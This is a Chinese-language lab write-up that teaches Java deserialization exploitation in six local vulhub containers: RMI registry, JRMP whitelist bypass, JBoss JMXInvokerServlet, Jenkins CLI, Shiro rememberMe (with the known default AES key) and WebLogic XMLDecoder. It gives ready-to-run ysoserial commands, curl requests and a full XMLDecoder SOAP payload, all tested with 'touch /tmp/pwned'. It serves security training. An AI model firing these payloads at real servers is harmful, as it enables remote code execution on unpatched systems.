---
aliases:
  - "/knowledge/01-competition/practice/web/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E9%85%8D%E5%A5%97%E9%A2%98wp/"
---
# Java 反序列化配套题 WP

更新时间：2026-07-22

这份 WP 不是单纯抄命令，而是按训练顺序把你要掌握的点串起来。

目标是：

- 跟着做完，知道 Java 反序列化题怎么看
- 知道先探测、再选 gadget、再落到具体协议
- 知道 `RMI / JRMP / JBoss / Jenkins / Shiro / XMLDecoder` 各自是什么

建议配合阅读：

- `S:\share\study\java\notes\java反序列化专题.md`
- `S:\share\study\java\README.md`

共享目录对应到 Kali：

- `~/Desktop/share/study/java`

---

# 0. 总体训练路线

这套题按下面顺序做：

1. `rmi-basic`
2. `rmi-bypass`
3. `jboss-jmx`
4. `jenkins-cli`
5. `shiro-rememberme`
6. `weblogic-10271`

为什么这样排：

- 前两题先把“原生 Java 反序列化”主线打通。
- 第三第四题把 payload 放进真实协议和真实中间件。
- 第五题补“加密包装后的反序列化”。
- 第六题补“XMLDecoder 这类广义 Java 对象恢复/解析利用”。

你做题时统一只验证命令执行，不做破坏性操作。

统一使用这种验证命令：

```bash
touch /tmp/pwned
```

如果容器里出现 `/tmp/pwned`，就说明利用成功。

---

# 1. 预备动作

## 1.1 判断

你现在不是缺环境，而是缺“把环境串起来做题”的步骤。

## 1.2 关键线索

我们已经准备好了：

- `vulhub` 环境库
- `ysoserial-frohoff`
- `ysoserial-wh1t3p1g`
- 常用脚本在 `scripts/`

## 1.3 解题步骤

先进入脚本目录：

```bash
cd ~/Desktop/share/study/java/scripts
```

列出题目：

```bash
bash list_vulhub_java_labs.sh
```

输出里有：

- `rmi-basic`
- `rmi-bypass`
- `jboss-jmx`
- `jenkins-cli`
- `shiro-rememberme`
- `weblogic-10271`

查看你的 Kali IP：

```bash
hostname -I | awk '{print $1}'
```

后面假设你的 Kali IP 是：

```text
192.168.70.145
```

## 1.4 结果判断

如果这一步没问题，你已经能开始做题。

## 1.5 下一步

进入第一题：`rmi-basic`

---

# 2. 题一：RMI Registry 基础反序列化

题目别名：`rmi-basic`

目录对应：

- `repos/vulhub/java/rmi-registry-bind-deserialization`

## 2.1 判断

这是最适合入门的 Java 原生反序列化题。

你在这题里要学会的是：

- 什么叫 RMI Registry 反序列化
- 什么叫“攻击时对方报错但命令照样执行”
- 什么叫 gadget 与 exploit 类分工

## 2.2 关键线索

这题不是普通 HTTP 参数反序列化，而是：

- 目标开放 `1099`
- 利用点在 RMI Registry 的绑定流程
- 利用工具是 `ysoserial.exploit.RMIRegistryExploit`

## 2.3 解题步骤

### 第一步：启动环境

```bash
cd ~/Desktop/share/study/java/scripts
bash start_vulhub_java_lab.sh rmi-basic
```

这一步会：

- build 环境
- 用你的 Kali IP 作为 `RMIIP`
- 启动容器并映射 `1099`

查看容器：

```bash
docker ps --format 'table {{.Names}}\t{{.Ports}}\t{{.Status}}'
```

### 第二步：生成并发送 payload

直接使用我们已经准备好的脚本：

```bash
cd ~/Desktop/share/study/java/repos/ysoserial-frohoff
java -cp target/ysoserial-0.0.6-SNAPSHOT-all.jar \
  ysoserial.exploit.RMIRegistryExploit 127.0.0.1 1099 \
  CommonsCollections6 'touch /tmp/pwned'
```

说明：

- `127.0.0.1 1099` 是 Kali 本机映射出来的服务
- `CommonsCollections6` 是利用链
- `touch /tmp/pwned` 是验证命令

### 第三步：验证命令是否执行

先看容器名：

```bash
docker ps --format '{{.Names}}'
```

然后进容器验证：

```bash
docker exec -it <容器名> sh -c 'ls -l /tmp/pwned'
```

## 2.4 Payload / 脚本

核心命令：

```bash
java -cp target/ysoserial-0.0.6-SNAPSHOT-all.jar \
  ysoserial.exploit.RMIRegistryExploit 127.0.0.1 1099 \
  CommonsCollections6 'touch /tmp/pwned'
```

## 2.5 使用方法

重点观察：

- 可能会看到异常/报错
- 但报错不代表失败
- 核心看 `/tmp/pwned` 是否出现

## 2.6 结果判断

如果 `/tmp/pwned` 在容器里存在，说明你已经掌握：

- 原生反序列化入口
- gadget 选择
- exploit 类的作用

## 2.7 下一步

进入 `rmi-bypass`，学习为什么高版本要绕白名单。

---

# 3. 题二：RMI Registry 白名单绕过

题目别名：`rmi-bypass`

目录对应：

- `repos/vulhub/java/rmi-registry-bind-deserialization-bypass`

## 3.1 判断

这是进阶题。

这题的重点不是“再打一遍 RMI”，而是理解：

- 为什么 JDK 8u121 以后老方法不够用了
- 什么是白名单
- 什么是二段利用
- 为什么要开 `JRMPListener`

## 3.2 关键线索

白名单只允许部分类型被反序列化，所以攻击思路变成：

1. 先送一个白名单允许的对象
2. 再让目标去连你的 `JRMPListener`
3. 第二段再触发真正的 gadget 链

## 3.3 解题步骤

### 第一步：启动环境

```bash
cd ~/Desktop/share/study/java/scripts
bash start_vulhub_java_lab.sh rmi-bypass
```

### 第二步：开 JRMPListener

新开一个终端：

```bash
cd ~/Desktop/share/study/java/scripts
bash run_jrmp_listener.sh 8888 CommonsCollections6 'touch /tmp/pwned'
```

这一步的意思是：

- 在本机 `8888` 起一个恶意 JRMP 服务
- 一旦目标回连，就把 `CommonsCollections6` 链送过去

### 第三步：发起绕过攻击

在另一个终端执行：

```bash
cd ~/Desktop/share/study/java/scripts
bash run_rmi_registry_exploit2.sh 127.0.0.1 1099 192.168.70.145 8888
```

参数含义：

- `127.0.0.1`：目标主机
- `1099`：目标 RMI Registry 端口
- `192.168.70.145`：你的 Kali IP
- `8888`：你开的 JRMPListener 端口

### 第四步：验证

```bash
docker ps --format '{{.Names}}'
docker exec -it <容器名> sh -c 'ls -l /tmp/pwned'
```

## 3.4 Payload / 脚本

开监听：

```bash
bash run_jrmp_listener.sh 8888 CommonsCollections6 'touch /tmp/pwned'
```

发起利用：

```bash
bash run_rmi_registry_exploit2.sh 127.0.0.1 1099 192.168.70.145 8888
```

## 3.5 使用方法

你要在脑子里建立这条链：

- `RMIRegistryExploit2` 不是直接弹命令
- 它先诱导目标去连接 `JRMPListener`
- 真正的 payload 在 `JRMPListener` 那一侧

## 3.6 结果判断

做完这题后，你要能回答：

- 为什么高版本要绕白名单
- 为什么这里是一种“二段利用”
- `JRMPListener` 的作用是什么

## 3.7 下一步

进入 `jboss-jmx`，把 payload 放进真实 HTTP 协议。

---

# 4. 题三：JBoss JMXInvokerServlet 反序列化

题目别名：`jboss-jmx`

目录对应：

- `repos/vulhub/jboss/JMXInvokerServlet-deserialization`

## 4.1 判断

这题重点是：

- payload 不再是直接打 RMI
- 而是作为 HTTP POST body 发到服务端
- 让你理解“Java 反序列化不等于只能打 RMI”

## 4.2 关键线索

危险路径：

- `/invoker/JMXInvokerServlet`

这类路径一看就应该警觉：

- Java 中间件
- 远程调用/管理接口
- 高概率存在对象读取

## 4.3 解题步骤

### 第一步：启动环境

```bash
cd ~/Desktop/share/study/java/scripts
bash start_vulhub_java_lab.sh jboss-jmx
```

等待服务起来后访问：

```text
http://127.0.0.1:8080/
```

### 第二步：生成序列化 payload

```bash
cd ~/Desktop/share/study/java/repos/ysoserial-frohoff
java -jar target/ysoserial-0.0.6-SNAPSHOT-all.jar \
  CommonsCollections6 'touch /tmp/pwned' > /tmp/jboss.ser
```

### 第三步：把 payload 作为 POST body 发出去

```bash
curl -i -s -k \
  -X POST \
  --data-binary @/tmp/jboss.ser \
  http://127.0.0.1:8080/invoker/JMXInvokerServlet
```

### 第四步：验证

```bash
docker ps --format '{{.Names}}'
docker exec -it <容器名> sh -c 'ls -l /tmp/pwned'
```

## 4.4 Payload / 脚本

生成 payload：

```bash
java -jar target/ysoserial-0.0.6-SNAPSHOT-all.jar \
  CommonsCollections6 'touch /tmp/pwned' > /tmp/jboss.ser
```

发送 payload：

```bash
curl -i -s -k -X POST --data-binary @/tmp/jboss.ser \
  http://127.0.0.1:8080/invoker/JMXInvokerServlet
```

## 4.5 使用方法

你要注意的是：

- 这里利用链没变，本质还是反序列化
- 变的是“payload 被送进去的方式”
- 以后见到 Java 中间件管理接口，第一反应就是想对象读取点

## 4.6 结果判断

如果你能独立把 payload 生成为 `.ser`，再发到 `JMXInvokerServlet`，这题就算吃透了。

## 4.7 下一步

进入 `jenkins-cli`，看另一种真实协议包装。

---

# 5. 题四：Jenkins CLI 反序列化

题目别名：`jenkins-cli`

目录对应：

- `repos/vulhub/jenkins/CVE-2017-1000353`

## 5.1 判断

这题和前面最大的不同是：

- 利用链不直接用通用 `ysoserial` 替代全部流程
- 它有自己那套 payload 生成方式和发送脚本
- 核心是 Jenkins CLI 对 `SignedObject` 的错误处理

## 5.2 关键线索

你做这题时要记住：

- 看到 `Jenkins CLI`
- 看到 `SignedObject`
- 看到独立 exploit 工具

说明这是特定产品场景，不是“拿一个 ysoserial 通吃”。

## 5.3 解题步骤

### 第一步：启动环境

```bash
cd ~/Desktop/share/study/java/scripts
bash start_vulhub_java_lab.sh jenkins-cli
```

等待服务起来后访问：

```text
http://127.0.0.1:8080/
```

### 第二步：下载官方利用工具和发送脚本

```bash
mkdir -p /tmp/jenkins-1000353
cd /tmp/jenkins-1000353
curl -LO https://github.com/vulhub/CVE-2017-1000353/releases/download/1.1/CVE-2017-1000353-1.1-SNAPSHOT-all.jar
curl -LO https://raw.githubusercontent.com/vulhub/CVE-2017-1000353/master/exploit.py
```

### 第三步：生成 payload

根据 `vulhub` 推荐，用 Java 8u292 容器生成：

```bash
docker run --rm -v /tmp/jenkins-1000353:/tmp openjdk:8u292 \
  bash -lc 'cd /tmp && java -jar CVE-2017-1000353-1.1-SNAPSHOT-all.jar jenkins_poc.ser "touch /tmp/pwned"'
```

### 第四步：发送 payload

```bash
cd /tmp/jenkins-1000353
python3 exploit.py http://127.0.0.1:8080 jenkins_poc.ser
```

### 第五步：验证

```bash
docker ps --format '{{.Names}}'
docker exec -it <容器名> sh -c 'ls -l /tmp/pwned'
```

## 5.4 Payload / 脚本

生成：

```bash
docker run --rm -v /tmp/jenkins-1000353:/tmp openjdk:8u292 \
  bash -lc 'cd /tmp && java -jar CVE-2017-1000353-1.1-SNAPSHOT-all.jar jenkins_poc.ser "touch /tmp/pwned"'
```

发送：

```bash
python3 exploit.py http://127.0.0.1:8080 jenkins_poc.ser
```

## 5.5 使用方法

这题要建立的意识是：

- 不同产品的反序列化入口，未必都用同一种 payload 生成流程
- 你不能只记 `ysoserial`
- 你要学会顺着产品漏洞说明选工具

## 5.6 结果判断

做完这题后，你要能回答：

- 为什么这里不是直接一个 curl 就完事
- 为什么要特定版本 Java 生成 payload
- 什么叫“产品特定漏洞利用流程”

## 5.7 下一步

进入 `shiro-rememberme`，学习加密包装后的反序列化。

---

# 6. 题五：Shiro rememberMe 反序列化

题目别名：`shiro-rememberme`

目录对应：

- `repos/vulhub/shiro/CVE-2016-4437`

## 6.1 判断

这题非常关键，因为它会让你意识到：

- 反序列化数据不一定裸奔
- 它可能被 Base64 包装
- 也可能被 AES 加密后塞进 Cookie

## 6.2 关键线索

你看到下面组合就要警觉：

- Java Web
- `rememberMe`
- Shiro
- Base64 长串
- 已知默认 key

## 6.3 解题步骤

### 第一步：启动环境

```bash
cd ~/Desktop/share/study/java/scripts
bash start_vulhub_java_lab.sh shiro-rememberme
```

访问：

```text
http://127.0.0.1:8080/
```

默认账号：

```text
admin:vulhub
```

### 第二步：生成原始序列化 payload

```bash
cd ~/Desktop/share/study/java/repos/ysoserial-frohoff
java -jar target/ysoserial-0.0.6-SNAPSHOT-all.jar \
  CommonsBeanutils1 'touch /tmp/pwned' > /tmp/poc.ser
```

### 第三步：加密 payload

新建一个加密程序：

```bash
cat >/tmp/TestRemember.java <<'EOF'
import org.apache.shiro.crypto.AesCipherService;
import org.apache.shiro.codec.CodecSupport;
import org.apache.shiro.util.ByteSource;
import org.apache.shiro.codec.Base64;
import java.nio.file.Files;
import java.nio.file.Paths;

public class TestRemember {
    public static void main(String[] args) throws Exception {
        byte[] payload = Files.readAllBytes(Paths.get("/tmp/poc.ser"));
        AesCipherService aes = new AesCipherService();
        byte[] key = Base64.decode(CodecSupport.toBytes("kPH+bIxk5D2deZiIxcaaaA=="));
        ByteSource ciphertext = aes.encrypt(payload, key);
        System.out.print(ciphertext.toString());
    }
}
EOF
```

准备依赖并编译：

```bash
mkdir -p /tmp/shiro-lab
cd /tmp/shiro-lab
curl -LO https://repo1.maven.org/maven2/org/apache/shiro/shiro-core/1.2.4/shiro-core-1.2.4.jar
cp /tmp/TestRemember.java .
javac -cp shiro-core-1.2.4.jar TestRemember.java
```

运行加密程序：

```bash
java -cp .:shiro-core-1.2.4.jar TestRemember > /tmp/rememberme.txt
```

### 第四步：把加密后的 payload 放进 Cookie

```bash
curl -i -s \
  -H "Cookie: rememberMe=$(cat /tmp/rememberme.txt)" \
  http://127.0.0.1:8080/
```

### 第五步：验证

```bash
docker ps --format '{{.Names}}'
docker exec -it <容器名> sh -c 'ls -l /tmp/pwned'
```

## 6.4 Payload / 脚本

生成原始 payload：

```bash
java -jar target/ysoserial-0.0.6-SNAPSHOT-all.jar \
  CommonsBeanutils1 'touch /tmp/pwned' > /tmp/poc.ser
```

发送 Cookie：

```bash
curl -i -s -H "Cookie: rememberMe=$(cat /tmp/rememberme.txt)" \
  http://127.0.0.1:8080/
```

## 6.5 使用方法

这题要记住的是：

- 不是所有 Java 反序列化点都直接收 `.ser`
- 很多时候你得先恢复它的协议包装
- `Shiro rememberMe` 的关键不是 gadget，而是：
  - 找到默认 key
  - 把恶意对象加密后塞回 Cookie

## 6.6 结果判断

如果你能把一个普通 `.ser` 变成 `rememberMe` Cookie，这题就算真的懂了。

## 6.7 下一步

进入最后一题 `weblogic-10271`，补广义的 Java 对象恢复利用。

---

# 7. 题六：WebLogic XMLDecoder

题目别名：`weblogic-10271`

目录对应：

- `repos/vulhub/weblogic/CVE-2017-10271`

## 7.1 判断

这题严格说不是经典 `ObjectInputStream.readObject()`，而是：

- `XMLDecoder`
- 通过 XML 构造 Java 对象
- 解析过程中触发命令执行

但在比赛里，它常被归到 Java 反序列化大类里一起训练。

## 7.2 关键线索

你看到：

- WebLogic
- `/wls-wsat/CoordinatorPortType`
- `XMLDecoder`

就要意识到：

- 这里不是 `.ser` 对象流
- 而是 XML 形式的对象恢复

## 7.3 解题步骤

### 第一步：启动环境

```bash
cd ~/Desktop/share/study/java/scripts
bash start_vulhub_java_lab.sh weblogic-10271
```

等待服务起来，访问：

```text
http://127.0.0.1:7001/
```

看到 `404` 反而说明服务通常已经起来了。

### 第二步：构造验证请求

```bash
cat >/tmp/weblogic-10271.xml <<'EOF'
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Header>
    <work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">
      <java version="1.4.0" class="java.beans.XMLDecoder">
        <void class="java.lang.ProcessBuilder">
          <array class="java.lang.String" length="3">
            <void index="0"><string>/bin/sh</string></void>
            <void index="1"><string>-c</string></void>
            <void index="2"><string>touch /tmp/pwned</string></void>
          </array>
          <void method="start"/>
        </void>
      </java>
    </work:WorkContext>
  </soapenv:Header>
  <soapenv:Body/>
</soapenv:Envelope>
EOF
```

### 第三步：发送请求

```bash
curl -i -s \
  -H 'Content-Type: text/xml' \
  --data-binary @/tmp/weblogic-10271.xml \
  http://127.0.0.1:7001/wls-wsat/CoordinatorPortType
```

### 第四步：验证

```bash
docker ps --format '{{.Names}}'
docker exec -it <容器名> sh -c 'ls -l /tmp/pwned'
```

## 7.4 Payload / 脚本

核心 XML：

```xml
<java version="1.4.0" class="java.beans.XMLDecoder">
  <void class="java.lang.ProcessBuilder">
    <array class="java.lang.String" length="3">
      <void index="0"><string>/bin/sh</string></void>
      <void index="1"><string>-c</string></void>
      <void index="2"><string>touch /tmp/pwned</string></void>
    </array>
    <void method="start"/>
  </void>
</java>
```

## 7.5 使用方法

这题要记住：

- Java 风险点不只在原生反序列化
- 只要是“可控数据 -> 危险对象恢复/构造”都要警惕
- `XMLDecoder` 是非常典型的变体

## 7.6 结果判断

做完后你应该能区分：

- 原生 `.ser` 反序列化
- RMI/JRMP 协议场景
- Cookie 加密包装场景
- XMLDecoder 这类广义对象恢复场景

## 7.7 下一步

回过头复盘这 6 题的共性和差异。

---

# 8. 六题做完后你应该会什么

## 8.1 判断

如果你只是“命令打成功了”，但说不出每题为什么这么打，那还不算会。

## 8.2 关键线索

这 6 题对应的能力点分别是：

- `rmi-basic`
  - 原生 RMI 反序列化入门
- `rmi-bypass`
  - 白名单绕过、二段利用、JRMP
- `jboss-jmx`
  - HTTP body 携带 `.ser`
- `jenkins-cli`
  - 产品特定 payload 生成与发送
- `shiro-rememberme`
  - 加密包装后的反序列化
- `weblogic-10271`
  - XMLDecoder 变体

## 8.3 解题步骤

你复盘时至少要能自己回答：

1. 入口在哪里？
2. 输入格式是什么？
3. 是否原生 `.ser`？
4. 是否需要包装、加密或二段利用？
5. 利用成功如何验证？

## 8.4 结果判断

下面这些问题你都能答出来，才算“都回了”：

- 为什么 `rmi-bypass` 需要 `JRMPListener`？
- 为什么 `jboss-jmx` 可以直接 POST 二进制？
- 为什么 `jenkins-cli` 不能简单套通用 curl 流程？
- 为什么 `shiro` 的关键是默认 key？
- 为什么 `weblogic-10271` 不属于严格意义上的原生序列化？

## 8.5 下一步

建议你做完这份 WP 后，再单独补三份文档：

1. `Java 反序列化检查清单`
2. `Shiro rememberMe 专题`
3. `RMI / JRMP / JNDI 关系图`

---

# 9. 最后给你的实战习惯

- 先识别，再利用，不要一上来无脑 RCE。
- 先用低风险验证链，再上命令执行链。
- 有报错不等于失败，要以验证点为准。
- 每做完一题，强制写出：
  - 入口
  - 数据格式
  - 利用链
  - 验证点
  - 变体

如果你愿意，下一步我可以继续直接补：

- `Shiro rememberMe 专题.md`
- `Java 反序列化检查清单.md`
- `第一题 rmi-basic 逐步截图版 WP.md`
